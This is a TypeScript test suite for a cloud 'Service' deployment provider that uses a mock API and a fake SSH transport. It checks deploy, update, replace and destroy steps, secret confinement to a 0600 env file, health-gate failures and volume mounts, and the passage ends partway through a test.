import { existsSync, readdirSync, readFileSync } from "node:fs";
import { join } from "node:path";
/**
 * `Cloud.Service` offline: a real `stack.deploy` / update / replace /
 * `stack.destroy` against the mock Cloud API (servers, volumes) through the
 * real provider, with real Rolldown bundling of the fixtures, and a FAKE SSH
 * transport (`SshConnector`) that records every `exec`/`scp` and answers
 * like a healthy Ubuntu box, or not, per test. The mock's servers get a
 * public address the way the live API reports them (a watcher fills
 * `ip_addresses` while they boot).
 *
 * What runs on a real server is proven by `Service.local.test.ts` (the same
 * bundles run with `node`) and by the one live suite
 * (`live/SharedServer.live.test.ts`).
 */
import { expect } from "@alchemy.run/test";
import * as Test from "@alchemy.run/test/Alchemy";
import { formatPlanLines } from "alchemy/Cli/LoggingCli";
import * as Output from "alchemy/Output";
import { CurrentRuntimeContext } from "alchemy/RuntimeContext";
import * as Effect from "effect/Effect";
import * as Layer from "effect/Layer";
import * as Redacted from "effect/Redacted";
import * as Schedule from "effect/Schedule";
import { appDirOf, renderUnit } from "../../src/Cloud/hosted.ts";
import * as BetterStack from "../../src/index.ts";
import { WaitBudgets } from "../../src/internal/budget.ts";
import * as Cloud from "../../src/sdk/services/cloud.ts";
import { forFile, mode, name as name_, providers } from "../support/index.ts";
import Api from "./fixtures/service/api.ts";
import { Ping } from "./fixtures/service/async-stack.ts";
import Observed, { Logs } from "./fixtures/service/observed.ts";
import { Box } from "./fixtures/service/shared.ts";
import Worker from "./fixtures/service/worker.ts";

// ---------------------------------------------------------------------------
// The fake SSH transport
// ---------------------------------------------------------------------------

interface Op {
  readonly host: string;
  readonly kind: "connect" | "exec" | "scp" | "close";
  readonly command?: string;
  readonly remote?: string;
  readonly bytes?: Uint8Array<ArrayBufferLike>;
  /** The mode a copy was asked to be created with. */
  readonly mode?: number;
}

/** Every SSH operation any Service ran, in order. */
const ops: Array<Op> = [];
/** Hosts whose `/health` never answers. */
const unhealthy = new Set<string>();
/** Hosts whose `cloud-init status --wait` never returns. */
const hangs = new Set<string>();
/** Hosts on which installing Node.js fails. */
const noNode = new Set<string>();

const JOURNAL = "Dec 01 12:00:00 box node[123]: Error: listen EADDRINUSE: address already in use";

/** The host key each fake server presents, once it has been seen (pinned) or rotated. */
const presented = new Map<string, string>();
/** Every SSH target a Service connected with, in order. */
const targets: Array<BetterStack.Cloud.SshTarget> = [];

/** What OpenSSH does with `StrictHostKeyChecking=yes`: a pinned key that isn't presented is refused. */
const hostKeyCheck = (target: BetterStack.Cloud.SshTarget, command: string) => {
  const shown = presented.get(target.host);
  if (target.hostKey === undefined || shown === undefined) return undefined;
  return shown === target.hostKey
    ? undefined
    : new BetterStack.Cloud.SshError({
        message: `${target.host} did not present the host key pinned for it`,
        host: target.host,
        command,
        code: 255,
        stderr: "Host key verification failed.",
        reason: "host-key-mismatch",
      });
};

const fakeConnect: BetterStack.Cloud.SshConnect = (target) =>
  Effect.sync(() => {
    const host = target.host;
    targets.push(target);
    if (target.hostKey !== undefined && !presented.has(host)) presented.set(host, target.hostKey);
    ops.push({ host, kind: "connect" });
    const exec = (command: string) =>
      Effect.suspend(() => {
        const refused = hostKeyCheck(target, command);
        if (refused !== undefined) return Effect.fail(refused);
        ops.push({ host, kind: "exec", command });
        if (command.includes("cloud-init status --wait") && hangs.has(host)) return Effect.never;
        if (command.includes("not ready") && unhealthy.has(host)) {
          return Effect.fail(
            new BetterStack.Cloud.SshError({
              message: "ssh exited 43",
              host,
              command,
              code: 43,
              stderr: `unit not ready\n● unit.service - failed\n${JOURNAL}\n`,
            }),
          );
        }
        if (command.includes("deb.nodesource.com") && noNode.has(host)) {
          return Effect.fail(
            new BetterStack.Cloud.SshError({
              message: "ssh exited 42",
              host,
              command,
              code: 42,
              stderr: "curl: (6) Could not resolve host: deb.nodesource.com\nnode install failed\n",
            }),
          );
        }
        return Effect.succeed({ stdout: "", stderr: "", code: 0 });
      });
    const scp = (
      local: string | Uint8Array<ArrayBufferLike>,
      remote: string,
      options?: { readonly mode?: number },
    ) =>
      Effect.suspend(() => {
        const refused = hostKeyCheck(target, `scp ${remote}`);
        return refused !== undefined ? Effect.fail(refused) : Effect.void;
      }).pipe(
        Effect.andThen(
          Effect.sync(() => {
            ops.push({
              host,
              kind: "scp",
              remote,
              bytes: typeof local === "string" ? new TextEncoder().encode(local) : local,
              mode: options?.mode,
            });
          }),
        ),
      );
    const close = Effect.sync(() => {
      ops.push({ host, kind: "close" });
    });
    return { exec, scp, close };
  });

/** A readable name for each step a deploy performs. */
const stepOf = (op: Op): string => {
  if (op.kind !== "exec") return op.kind === "scp" ? `scp ${op.remote}` : op.kind;
  const c = op.command!;
  if (c === "true") return "ssh-ready";
  if (c.includes("cloud-init status --wait")) return "tools";
  if (c.includes("deb.nodesource.com")) return "node";
  if (c.includes("install -y docker.io")) return "docker";
  if (c.includes("mount -t")) return "mount";
  if (c.includes("/etc/alchemy/mounts") && c.includes("umount")) return "unmount";
  if (c.startsWith("chmod 600")) return "chmod env";
  if (c.includes("docker load")) return "start image";
  if (c.includes("systemctl enable --now") && c.includes("unzip")) return "start";
  if (c.includes("not ready")) return "health";
  if (c.includes("systemctl disable --now")) return "remove";
  return `exec ${c.slice(0, 30)}`;
};

const opsOn = (host: string | undefined) => ops.filter((op) => op.host === host);
const stepsOn = (host: string | undefined, since = 0) => opsOn(host).slice(since).map(stepOf);
const fileOn = (host: string | undefined, remote: string) =>
  new TextDecoder().decode(
    opsOn(host)
      .filter((op) => op.kind === "scp" && op.remote === remote)
      .at(-1)?.bytes,
  );
const commandsOn = (host: string | undefined) =>
  opsOn(host)
    .filter((op) => op.kind === "exec")
    .map((op) => op.command!);

// ---------------------------------------------------------------------------
// Providers and the mock
// ---------------------------------------------------------------------------

const offline = providersWith({
  "*": { timeout: "10 seconds", interval: "5 millis" },
  "BetterStack.Cloud.Server:ssh": { timeout: "300 millis", interval: "5 millis" },
  "BetterStack.Cloud.Service:ssh": { timeout: "100 millis", interval: "5 millis" },
  "BetterStack.Cloud.Service:health": { timeout: "4 seconds", interval: "2 seconds" },
  "BetterStack.Cloud.Service:device": { timeout: "200 millis", interval: "10 millis" },
  "BetterStack.Cloud.Service:step-tools": { timeout: "300 millis", interval: "10 millis" },
});

function providersWith(budgets: WaitBudgets) {
  return providers().pipe(
    Layer.provide(
      Layer.mergeAll(
        Layer.succeed(WaitBudgets, budgets),
        Layer.succeed(BetterStack.Cloud.SshReadiness, () => Effect.void),
        Layer.succeed(BetterStack.Cloud.SshConnector, fakeConnect),
        Layer.succeed(BetterStack.Cloud.ServiceImageBuilder, (source) =>
          Effect.succeed(new TextEncoder().encode(`image-archive:${source.platform}`)),
        ),
      ),
    ),
  );
}

const { test } = Test.make({ providers: offline });
const run = test.provider.skipIf(mode !== "offline");
const options = { tags: ["provider:betterstack:cloud", "unit"], timeout: 120_000 };

const here = forFile(import.meta.path);

/**
 * The mock gives servers no public addresses. While `effect` runs, give every
 * server without one an IPv4 and an IPv6 the way the live API reports them.
 */
const withAddresses = <A, E, R>(effect: Effect.Effect<A, E, R>) =>
  Effect.gen(function* () {
    const watcher = Effect.sync(() => {
      for (const server of here.mock.all("cloud", "server")) {
        const ips = server.attributes.ip_addresses as Array<unknown> | undefined;
        if (server.deleted || (ips !== undefined && ips.length > 0)) continue;
        const n = (Number(server.id) % 250) + 1;
        here.mock.update("cloud", "server", server.id, {
          ip_addresses: [
            { id: `v4-${server.id}`, ip: `203.0.113.${n}`, type: "ipv4", reserved_ip: false },
            { id: `v6-${server.id}`, ip: `2001:db8::${n}`, type: "ipv6", reserved_ip: false },
          ],
        });
      }
    }).pipe(Effect.repeat(Schedule.spaced("1 millis")), Effect.asVoid);
    return yield* Effect.raceFirst(effect, Effect.andThen(watcher, Effect.never));
  });

const team = mode === "offline" ? { teamId: "t1" } : {};
const fixture = (name: string) => new URL(`./fixtures/service/${name}`, import.meta.url).href;

const deployServer = (id: string, props: Partial<BetterStack.Cloud.ServerProps> = {}) =>
  BetterStack.Cloud.Server(id, { ...team, serverType: "AM1", image: "ubuntu-26-04", ...props });

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

run(
  "an HTTP Service: cloud-init, Node, archive, env file, unit, systemctl, /health; no-op; delete",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const secret = "s3cr3t-token-value";
      const deploy = () =>
        stack.deploy(
          Effect.gen(function* () {
            const server = yield* Box;
            const api = yield* Api;
            // A second, inline Service on its own server, with a secret in its env.
            const secretBox = yield* deployServer("SecretBox");
            const secretive = yield* BetterStack.Cloud.Service("Secretive", {
              server: secretBox,
              main: fixture("async-handler.ts"),
              port: 3005,
              env: { API_SECRET: Redacted.make(secret), PLAIN: "visible" },
            });
            return { server, api, secretBox, secretive };
          }),
        );
      const { server, api, secretBox, secretive } = yield* withAddresses(deploy());
      const host = server.sshHost;
      expect(host).toMatch(/^203\.0\.113\./);

      // Attributes.
      expect(api.serverId).toEqual(server.id);
      expect(api.availabilityZone).toEqual(server.availabilityZone);
      expect(api.ipv4).toEqual(server.ipv4);
      expect(api.ipv6).toEqual(server.ipv6);
      expect(api.port).toEqual(3000);
      expect(api.url).toEqual(`http://${server.ipv4}:3000`);
      expect(api.unitName).toMatch(/^[a-z0-9-]+$/);
      expect(api.code.hash).toMatch(/^[0-9a-f]{64}$/);
      expect(api.volumes).toEqual([]);
      expect(secretive.unitName).not.toEqual(api.unitName);

      // The exact sequence of the Api deploy, one session.
      const unit = api.unitName;
      const appDir = appDirOf(unit);
      expect(stepsOn(host)).toEqual([
        "connect",
        "ssh-ready",
        "tools",
        "node",
        `scp ${appDir}/bundle.zip`,
        `scp ${appDir}/env`,
        "chmod env",
        `scp /etc/systemd/system/${unit}.service`,
        "start",
        "health",
        "close",
      ]);

      const commands = commandsOn(host).filter((c) => c.includes(unit));
      const tools = commands.find((c) => c.includes("cloud-init"))!;
      expect(tools).toContain("cloud-init status --wait");
      expect(tools).toContain(`mkdir -p '${appDir}'`);
      const start = commands.find((c) => c.includes("systemctl enable --now"))!;
      expect(start).toContain(`unzip -o -q '${appDir}/bundle.zip' -d '${appDir}'`);
      expect(start).toContain("systemctl daemon-reload");
      expect(start).toContain(`systemctl enable --now ${unit}.service`);
      expect(start).toContain(`systemctl restart ${unit}.service`);
      const health = commands.find((c) => c.includes("not ready"))!;
      expect(health).toContain(`systemctl is-active --quiet ${unit}.service`);
      expect(health).toContain("http://127.0.0.1:3000/health");
      expect(health).toContain("seq 1 2");
      expect(health).toContain(`journalctl -u ${unit}.service -n 80`);

      // The archive is a zip of the bundle; the unit file is exactly the rendered unit.
      const archive = opsOn(host).find((op) => op.remote === `${appDir}/bundle.zip`)!.bytes!;
      expect([archive[0], archive[1]]).toEqual([0x50, 0x4b]);
      expect(fileOn(host, `/etc/systemd/system/${unit}.service`)).toEqual(
        renderUnit({ unitName: unit, entryRel: "index.mjs", mounts: [] }),
      );
      const unitText = fileOn(host, `/etc/systemd/system/${unit}.service`);
      expect(unitText).toContain(`ExecStart=/usr/bin/env node ${appDir}/index.mjs`);
      expect(unitText).toContain("Restart=always");
      expect(unitText).toContain(`EnvironmentFile=-${appDir}/env`);
      // The env file is created 0600, never readable by others even briefly (finding Y11).
      expect(opsOn(host).find((op) => op.remote === `${appDir}/env`)?.mode).toEqual(0o600);

      // The env file: Alchemy's variables, PORT and the props' env.
      const env = fileOn(host, `${appDir}/env`);
      expect(env.split("\n").filter(Boolean)).toEqual([
        `ALCHEMY_PHASE="runtime"`,
        expect.stringMatching(/^ALCHEMY_STACK_NAME=".+"$/),
        `ALCHEMY_STAGE="${stack.stage}"`,
        `GREETING="hello"`,
        `HOST="0.0.0.0"`,
        `PORT="3000"`,
      ]);

      // Secrets: in the env file on the server, nowhere else.
      const secretHost = secretBox.sshHost;
      const secretEnv = fileOn(secretHost, `${appDirOf(secretive.unitName)}/env`);
      expect(secretEnv).toContain(`API_SECRET="${secret}"`);
      expect(secretEnv).toContain(`PLAIN="visible"`);
      expect(ops.some((op) => (op.command ?? op.remote ?? "").includes(secret))).toBe(false);
      expect(JSON.stringify(secretive)).not.toContain(secret);
      expect(JSON.stringify(api)).not.toContain(secret);
      expect(here.mock.requests().some((r) => JSON.stringify(r.body ?? "").includes(secret))).toBe(
        false,
      );

      // No-op redeploy: no SSH at all (not even a connection) and no API write.
      const touched = () => opsOn(host).length + opsOn(secretHost).length;
      const before = touched();
      const writes = here.mock.requests().filter((r) => r.method !== "GET").length;
      yield* withAddresses(deploy());
      expect(touched()).toEqual(before);
      expect(here.mock.requests().filter((r) => r.method !== "GET").length).toEqual(writes);

      // Delete: the unit is stopped, disabled and its files removed.
      const mark = opsOn(host).length;
      yield* stack.destroy();
      const removes = opsOn(host)
        .slice(mark)
        .filter((op) => op.kind === "exec")
        .map((op) => op.command!);
      const removeApi = removes.find((c) => c.includes(`disable --now ${unit}.service`))!;
      expect(removeApi).toContain(`systemctl disable --now ${unit}.service`);
      expect(removeApi).toContain(`rm -f /etc/systemd/system/${unit}.service`);
      expect(removeApi).toContain(`rm -rf '${appDir}'`);
      expect(removeApi).toContain("systemctl daemon-reload");
      expect(
        commandsOn(secretHost).some((c) =>
          c.includes(`disable --now ${secretive.unitName}.service`),
        ),
      ).toBe(true);
      // The Services went before their server.
      const gone = yield* here.sdk(Cloud.getServer({ id: server.id })).pipe(
        Effect.map((s) => s.status),
        Effect.catchTag("NotFound", () => Effect.succeed("gone")),
      );
      // The mock keeps answering a deleted server as `destroyed` (as the live API does).
      expect(gone).toEqual("destroyed");
    }),
  options,
);

run(
  "a background Service: no PORT, the gate is only `active`; several Services share one server",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const deployed = yield* withAddresses(
        stack.deploy(
          Effect.gen(function* () {
            const server = yield* Box;
            const worker = yield* Worker;
            const api = yield* Api;
            const ping = yield* Ping;
            return { server, worker, api, ping };
          }),
        ),
      );
      const host = deployed.server.sshHost;
      const units = [deployed.worker.unitName, deployed.api.unitName, deployed.ping.unitName];
      expect(new Set(units).size).toEqual(3);
      for (const service of [deployed.worker, deployed.api, deployed.ping]) {
        expect(service.serverId).toEqual(deployed.server.id);
        expect(fileOn(host, `/etc/systemd/system/${service.unitName}.service`)).toContain(
          `ExecStart=/usr/bin/env node ${appDirOf(service.unitName)}/index.mjs`,
        );
      }
      const workerEnv = fileOn(host, `${appDirOf(deployed.worker.unitName)}/env`);
      expect(workerEnv).not.toContain("PORT=");
      expect(workerEnv).toContain(`MARKER_FILE="/tmp/alchemy-worker-marker"`);
      const workerHealth = commandsOn(host).find(
        (c) => c.includes("not ready") && c.includes(deployed.worker.unitName),
      )!;
      expect(workerHealth).toContain(
        `systemctl is-active --quiet ${deployed.worker.unitName}.service && true`,
      );
      expect(workerHealth).not.toContain("curl");
      // The async Service's env: numbers become strings.
      const pingEnv = fileOn(host, `${appDirOf(deployed.ping.unitName)}/env`);
      expect(pingEnv).toContain(`COUNT="3"`);
      expect(pingEnv).toContain(`PORT="3001"`);
      expect(deployed.ping.url).toEqual(`http://${deployed.server.ipv4}:3001`);
      yield* stack.destroy();
    }),
  options,
);

run(
  "code and env changes update in place (re-copy, restart); a new server replaces the Service",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const deploy = (input: { main: string; greeting: string; on: "a" | "b" }) =>
        withAddresses(
          stack.deploy(
            Effect.gen(function* () {
              const a = yield* deployServer("A");
              const b = yield* deployServer("B");
              const service = yield* BetterStack.Cloud.Service("Pinger", {
                server: input.on === "a" ? a : b,
                main: fixture(input.main),
                port: 3001,
                env: { GREETING: input.greeting },
              });
              return { a, b, service };
            }),
          ),
        );
      const first = yield* deploy({ main: "async-handler.ts", greeting: "one", on: "a" });
      const hostA = first.a.sshHost;
      const hostB = first.b.sshHost;
      const unit = first.service.unitName;
      const appDir = appDirOf(unit);
      expect(first.service.serverId).toEqual(first.a.id);

      // Env change: same code hash, new env file, restarted.
      const mark1 = opsOn(hostA).length;
      const second = yield* deploy({ main: "async-handler.ts", greeting: "two", on: "a" });
      expect(second.service.code.hash).toEqual(first.service.code.hash);
      expect(second.service.unitName).toEqual(unit);
      expect(stepsOn(hostA, mark1)).toContain("start");
      expect(fileOn(hostA, `${appDir}/env`)).toContain(`GREETING="two"`);

      // Code change: new hash, new archive.
      const mark2 = opsOn(hostA).length;
      const third = yield* deploy({ main: "async-handler-v2.ts", greeting: "two", on: "a" });
      expect(third.service.code.hash).not.toEqual(first.service.code.hash);
      expect(stepsOn(hostA, mark2)).toEqual([
        "connect",
        "ssh-ready",
        "tools",
        "node",
        `scp ${appDir}/bundle.zip`,
        `scp ${appDir}/env`,
        "chmod env",
        `scp /etc/systemd/system/${unit}.service`,
        "start",
        "health",
        "close",
      ]);

      // A new server: deployed on B, then removed from A.
      const mark3 = opsOn(hostA).length;
      const moved = yield* deploy({ main: "async-handler-v2.ts", greeting: "two", on: "b" });
      expect(moved.service.serverId).toEqual(first.b.id);
      expect(moved.service.url).toEqual(`http://${first.b.ipv4}:3001`);
      expect(stepsOn(hostB)).toContain("start");
      expect(fileOn(hostB, `/etc/systemd/system/${moved.service.unitName}.service`)).toContain(
        "Restart=always",
      );
      expect(stepsOn(hostA, mark3)).toEqual(["connect", "remove", "close"]);
      expect(commandsOn(hostA).at(-1)).toContain(`systemctl disable --now ${unit}.service`);
      yield* stack.destroy();
    }),
  options,
);

run(
  "a /health that never answers fails the deploy with ServiceNotHealthy and the unit's journal",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const sickBox = yield* withAddresses(stack.deploy(deployServer("SickBox")));
      unhealthy.add(sickBox.sshHost!);
      const error = yield* withAddresses(
        stack.deploy(
          Effect.gen(function* () {
            const server = yield* deployServer("SickBox");
            return yield* BetterStack.Cloud.Service("Sick", {
              server,
              main: fixture("async-handler.ts"),
              port: 3001,
            });
          }),
        ),
      ).pipe(Effect.flip);
      expect(error._tag).toEqual("ServiceNotHealthy");
      const notHealthy = error as unknown as BetterStack.Cloud.ServiceNotHealthy;
      expect(notHealthy.unitName).toMatch(/^[a-z0-9-]+$/);
      // The unit was installed and started before the gate failed, then taken off the server
      // again: a failed create leaves no attributes, so nothing could remove it later (seen
      // live 2026-12-01: the unit crash-looped on after the Service left the stack).
      const steps = stepsOn(sickBox.sshHost);
      expect(steps.slice(steps.lastIndexOf("start"))).toEqual([
        "start",
        "health",
        "remove",
        "close",
      ]);
      expect(commandsOn(sickBox.sshHost).at(-1)).toContain(
        `systemctl disable --now ${notHealthy.unitName}.service`,
      );
      expect(notHealthy.journal).toContain(JOURNAL);
      expect(notHealthy.message).toContain(JOURNAL);

      // A failed UPDATE keeps the unit (state still has it).
      unhealthy.delete(sickBox.sshHost!);
      const deploySick = (main: string) =>
        withAddresses(
          stack.deploy(
            Effect.gen(function* () {
              const server = yield* deployServer("SickBox");
              return yield* BetterStack.Cloud.Service("Sick", {
                server,
                main: fixture(main),
                port: 3001,
              });
            }),
          ),
        );
      const healthy = yield* deploySick("async-handler.ts");
      unhealthy.add(sickBox.sshHost!);
      const mark = opsOn(sickBox.sshHost).length;
      expect((yield* deploySick("async-handler-v2.ts").pipe(Effect.flip))._tag).toEqual(
        "ServiceNotHealthy",
      );
      expect(stepsOn(sickBox.sshHost, mark)).not.toContain("remove");
      unhealthy.delete(sickBox.sshHost!);
      yield* stack.destroy();
      expect(
        commandsOn(sickBox.sshHost).some((c) =>
          c.includes(`systemctl disable --now ${healthy.unitName}.service`),
        ),
      ).toBe(true);
    }),
  options,
);

run(
  "Node.js missing and not installable (own userData) fails with ServiceHostSetupFailed; bootstrap: false fails with ServiceError",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const custom = yield* withAddresses(
        stack.deploy(deployServer("Custom", { userData: "#cloud-config\npackages: [htop]\n" })),
      );
      noNode.add(custom.sshHost!);
      const error = yield* withAddresses(
        stack.deploy(
          Effect.gen(function* () {
            const server = yield* deployServer("Custom", {
              userData: "#cloud-config\npackages: [htop]\n",
            });
            return yield* BetterStack.Cloud.Service("NoNode", {
              server,
              main: fixture("async-handler.ts"),
              port: 3001,
            });
          }),
        ),
      ).pipe(Effect.flip);
      expect(error._tag).toEqual("ServiceHostSetupFailed");
      const setup = error as unknown as BetterStack.Cloud.ServiceHostSetupFailed;
      expect(setup.step).toEqual("node");
      expect(setup.message).toContain("userData");
      expect(setup.output).toContain("deb.nodesource.com");
      // Nothing was copied after the failed install.
      expect(opsOn(custom.sshHost).some((op) => op.kind === "scp")).toBe(false);
      yield* stack.destroy();

      const plain = yield* withAddresses(
        stack.deploy(
          Effect.gen(function* () {
            const server = yield* deployServer("Plain", {
              bootstrap: false,
              sshKeys: ["own-key"],
            });
            return yield* BetterStack.Cloud.Service("OnPlain", {
              server,
              main: fixture("async-handler.ts"),
            });
          }),
        ),
      ).pipe(Effect.flip);
      expect(plain._tag).toEqual("ServiceError");
      expect((plain as unknown as BetterStack.Cloud.ServiceError).reason).toEqual("no-deploy-key");
      yield* stack.destroy();
    }),
  options,
);

run(
  "MountVolume: attach through the API, mount + fstab over SSH, shared by two Services, unmounted when unbound",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      // The volume starts attached to another server.
      const base = yield* withAddresses(
        stack.deploy(
          Effect.gen(function* () {
            const other = yield* deployServer("Other");
            const server = yield* deployServer("Main");
            const volume = yield* BetterStack.Cloud.Volume("Data", {
              serverId: other.id,
              sizeGb: 10,
              format: "ext4",
            });
            return { other, server, volume };
          }),
        ),
      );
      const device = `/dev/disk/by-id/scsi-0BS_Volume_${base.volume.id}`;
      here.mock.update("cloud", "volume", base.volume.id, { device_path: device });

      const withMount = (mounted: { files: boolean; reader: boolean }) =>
        Effect.gen(function* () {
          const other = yield* deployServer("Other");
          const server = yield* deployServer("Main");
          // After create, the Volume leaves its attachment to the Services.
          const volume = yield* BetterStack.Cloud.Volume("Data", { sizeGb: 10, format: "ext4" });
          const impl = Effect.gen(function* () {
            const mount = yield* BetterStack.Cloud.MountVolume(volume, { path: "/data" });
            return { fetch: Effect.succeed(mount.path as never) };
          }).pipe(Effect.provide(BetterStack.Cloud.MountVolumeLive));
          const files = mounted.files
            ? yield* BetterStack.Cloud.Service("Files", { server, main: fixture("api.ts") }, impl)
            : yield* BetterStack.Cloud.Service("Files", { server, main: fixture("api.ts") });
          const reader = mounted.reader
            ? yield* BetterStack.Cloud.Service("Reader", { server, main: fixture("api.ts") }, impl)
            : undefined;
          return { other, server, volume, files, reader };
        });

      const mark = here.mock.mark();
      const mounted = yield* withAddresses(stack.deploy(withMount({ files: true, reader: true })));
      const host = mounted.server.sshHost;
      expect(mounted.files.volumes).toEqual([{ volumeId: base.volume.id, path: "/data" }]);
      expect(mounted.reader?.volumes).toEqual([{ volumeId: base.volume.id, path: "/data" }]);
      // One detach from the other server, one attach to this one, for both Services.
      const volumeOps = here.mock
        .requests({ since: mark } as never)
        .map((r) => r.operationId)
        .filter((op) => op === "attach_volume" || op === "detach_volume");
      expect(volumeOps).toEqual(["detach_volume", "attach_volume"]);
      const live = yield* here.sdk(Cloud.getVolume({ id: base.volume.id }));
      expect(live.serverId).toEqual(mounted.server.id);

      const mounts = commandsOn(host).filter((c) => c.includes("mount -t"));
      expect(mounts.length).toEqual(2);
      for (const script of mounts) {
        expect(script).toContain(`mkdir -p '/data'`);
        expect(script).toContain(`DEV='${device}'`);
        expect(script).toContain(`mount -t 'ext4' "$DEV" '/data'`);
        expect(script).toContain(`SRC='${device}'`);
        expect(script).toContain(
          `printf '%s %s %s defaults,nofail 0 2\\n' "$SRC" '/data' 'ext4' >> "$FSTAB"`,
        );
        expect(script).toContain('MARKERS="${ALCHEMY_MOUNTS:-/etc/alchemy/mounts}"');
      }
      expect(mounts.some((c) => c.includes(`$MARKERS/data/${mounted.files.unitName}`))).toBe(true);
      expect(mounts.some((c) => c.includes(`$MARKERS/data/${mounted.reader!.unitName}`))).toBe(
        true,
      );
      const unit = fileOn(host, `/etc/systemd/system/${mounted.files.unitName}.service`);
      expect(unit).toContain("RequiresMountsFor=/data");

      // Unbind it from Files: Files drops its use of the mount; Reader still holds it.
      const before = opsOn(host).length;
      const unbound = yield* withAddresses(stack.deploy(withMount({ files: false, reader: true })));
      expect(unbound.files.volumes).toEqual([]);
      const unmount = opsOn(host)
        .slice(before)
        .filter((op) => op.kind === "exec" && stepOf(op) === "unmount")
        .map((op) => op.command!);
      expect(unmount.length).toEqual(1);
      expect(unmount[0]).toContain(`rm -f "$MARKERS/data/${mounted.files.unitName}"`);
      expect(unmount[0]).toContain(`umount '/data'`);
      expect(unmount[0]).toContain("/etc/fstab");
      expect(fileOn(host, `/etc/systemd/system/${mounted.files.unitName}.service`)).not.toContain(
        "RequiresMountsFor",
      );

      // Destroy: Reader, the last user, unmounts too.
      const end = opsOn(host).length;
      yield* stack.destroy();
      const last = opsOn(host)
        .slice(end)
        .filter((op) => op.kind === "exec" && stepOf(op) === "unmount")
        .map((op) => op.command!);
      expect(last.some((c) => c.includes(`$MARKERS/data/${mounted.reader!.unitName}`))).toBe(true);
    }),
  options,
);

run(
  "the container form: image built locally, Docker installed, archive + env + unit copied, docker load",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const context = join(import.meta.dir, "fixtures", "service", "container");
      const deploy = (greeting: string) =>
        withAddresses(
          stack.deploy(
            Effect.gen(function* () {
              const server = yield* deployServer("DockerBox");
              const service = yield* BetterStack.Cloud.Service("Boxed", {
                server,
                context,
                port: 3002,
                env: { GREETING: greeting, MULTI: "line one\nline two" },
              });
              return { server, service };
            }),
          ),
        );
      const { server, service } = yield* deploy("hi");
      const host = server.sshHost;
      const unit = service.unitName;
      const appDir = appDirOf(unit);
      expect(service.code.hash).toMatch(/^[0-9a-f]{32,64}$/);
      expect(stepsOn(host)).toEqual([
        "connect",
        "ssh-ready",
        "tools",
        "docker",
        `scp ${appDir}/image.tar`,
        `scp ${appDir}/env`,
        "chmod env",
        `scp /etc/systemd/system/${unit}.service`,
        "start image",
        "health",
        "close",
      ]);
      expect(fileOn(host, `${appDir}/image.tar`)).toEqual("image-archive:linux/amd64");
      const env = fileOn(host, `${appDir}/env`);
      expect(env).toContain(`GREETING="hi"`);
      expect(env).toContain(`MULTI="line one\nline two"`);
      expect(env).toContain(`ALCHEMY_DOCKER_ENV="`);
      expect(env).toContain("-e GREETING");
      expect(env).toContain("-e MULTI");
      expect(env).toContain("-e PORT");
      const unitText = fileOn(host, `/etc/systemd/system/${unit}.service`);
      expect(unitText).toContain(
        `docker run --rm --name ${unit} --network host $ALCHEMY_DOCKER_ENV`,
      );
      expect(unitText).toContain("Requires=docker.service");
      // The container's gate is `active` only (as on Hetzner).
      expect(commandsOn(host).find((c) => c.includes("not ready"))).not.toContain("curl");

      // An env change redeploys; an unchanged one doesn't touch the server.
      const before = opsOn(host).length;
      yield* deploy("hi");
      expect(opsOn(host).length).toEqual(before);
      yield* deploy("hello");
      expect(fileOn(host, `${appDir}/env`)).toContain(`GREETING="hello"`);
      yield* stack.destroy();
      expect(commandsOn(host).at(-1)).toContain(`docker rm -f ${unit}`);
    }),
  options,
);

run(
  "props that can't deploy fail with typed errors",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const both = yield* withAddresses(
        stack.deploy(
          Effect.gen(function* () {
            const server = yield* deployServer("BadBox");
            return yield* BetterStack.Cloud.Service("Both", {
              server,
              main: fixture("async-handler.ts"),
              context: "./nowhere",
            });
          }),
        ),
      ).pipe(Effect.flip);
      expect(both._tag).toEqual("ServiceError");
      expect((both as unknown as BetterStack.Cloud.ServiceError).reason).toEqual("main-or-context");
      const badKey = yield* withAddresses(
        stack.deploy(
          Effect.gen(function* () {
            const server = yield* deployServer("BadBox");
            return yield* BetterStack.Cloud.Service("BadKey", {
              server,
              main: fixture("async-handler.ts"),
              env: { "MY.KEY": "x" },
            });
          }),
        ),
      ).pipe(Effect.flip);
      expect(badKey._tag).toEqual("InvalidEnvKey");
      yield* stack.destroy();
    }),
  options,
);

run(
  "observability: a Telemetry.Source's token and host reach the env file, and only the env file",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const deployed = yield* withAddresses(
        stack.deploy(
          Effect.gen(function* () {
            const server = yield* Box;
            const logs = yield* Logs;
            const observed = yield* Observed;
            return { server, logs, observed };
          }),
        ),
      );
      const host = deployed.server.sshHost;
      const token = Redacted.value(deployed.logs.token as Redacted.Redacted<string>);
      expect(token.length).toBeGreaterThan(0);
      const env = fileOn(host, `${appDirOf(deployed.observed.unitName)}/env`);
      expect(env).toContain(`BETTERSTACK_SOURCE_TOKEN="${token}"`);
      expect(deployed.logs.ingestingHost).toEqual(expect.any(String));
      expect(env).toContain(`BETTERSTACK_INGESTING_HOST="${deployed.logs.ingestingHost}"`);
      expect(commandsOn(host).some((c) => c.includes(token))).toBe(false);
      expect(JSON.stringify(deployed.observed)).not.toContain(token);
      yield* stack.destroy();
    }),
  options,
);

run(
  "MountVolume: an attached volume the API reports no device for fails fast with reason 'device'; a mountPath alone is enough",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const deploy = (bind: boolean) =>
        withAddresses(
          stack.deploy(
            Effect.gen(function* () {
              const server = yield* deployServer("DevBox");
              const volume = yield* BetterStack.Cloud.Volume("DevData", {
                serverId: server.id,
                sizeGb: 10,
                format: "ext4",
              });
              const impl = Effect.gen(function* () {
                yield* BetterStack.Cloud.MountVolume(volume, { path: "/srv/data" });
              }).pipe(Effect.provide(BetterStack.Cloud.MountVolumeLive));
              const files = bind
                ? yield* BetterStack.Cloud.Service(
                    "DevFiles",
                    { server, main: fixture("api.ts") },
                    impl,
                  )
                : undefined;
              return { server, volume, files };
            }),
          ),
        );
